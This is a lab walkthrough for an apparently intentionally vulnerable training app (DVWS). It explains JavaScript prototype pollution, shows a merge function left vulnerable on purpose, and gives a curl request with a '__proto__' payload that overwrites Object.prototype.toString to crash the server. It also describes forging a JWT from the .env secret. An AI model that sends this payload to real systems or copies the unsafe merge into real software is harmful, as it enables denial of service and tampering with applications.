### Introduction

Prototype Pollution is a vulnerability affecting JavaScript. Prototype Pollution refers to the ability to inject properties into existing JavaScript language construct prototypes, such as objects. JavaScript allows all Object attributes to be altered, including their magical attributes such as `_proto_`, `constructor` and `prototype`. An attacker manipulates these attributes to overwrite, or pollute, a JavaScript application object prototype of the base object by injecting other values. Properties on the Object.prototype are then inherited by all the JavaScript objects through the prototype chain. When that happens, this leads to either denial of service by triggering JavaScript exceptions, or it tampers with the application source code to force the code path that the attacker injects, thereby leading to remote code execution.



### Details

Within DVWS, a prototype pollution vulnerability exists within the file upload area.

![dvwspp1](https://github.com/snoopysecurity/Public/raw/master/dvws/pp1.png)


A prototype polltion vulnerability exists in in the app 

```
// Vulnerable merge function in controllers/storage.js
const merge = (target, source) => {
    for (let key in source) {
        if (typeof source[key] === 'object' && source[key] !== null) {
            if (!target[key]) target[key] = {};
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
};

// Usage in post handler
if (req.body.metadata) {
    try {
        const metadata = JSON.parse(req.body.metadata);
        const fileData = {}; 
        merge(fileData, metadata);
    } catch (e) {
        // ignore
    }
}
```

To trigger a Denial of Service by polluting `Object.prototype.toString`:

1. __Obtain a JWT Token__: You need a valid token to access the endpoint. You can generate one using the secret `access` (found in `.env`) or log in to the application if running.
2. __Send the Malicious Request__: Use `curl` to send a POST request with the `metadata` field containing the pollution payload.

```bash
# Create a dummy XML file
echo "<root></root>" > test.xml

# Send the request
curl -X POST http://localhost:80/api/upload \
  -H "Authorization: Bearer <YOUR_JWT_TOKEN>" \
  -F "file=@test.xml" \
  -F 'metadata={"__proto__": {"toString": "POLLUTED"}}'
```

__Expected Result__: The server should process the request. Since `Object.prototype.toString` is now overwritten with the string `"POLLUTED"`, subsequent operations on the server that rely on implicit string conversion of objects (which uses `.toString()`) will likely fail or throw errors, causing the application to crash or become unresponsive (Denial of Service).

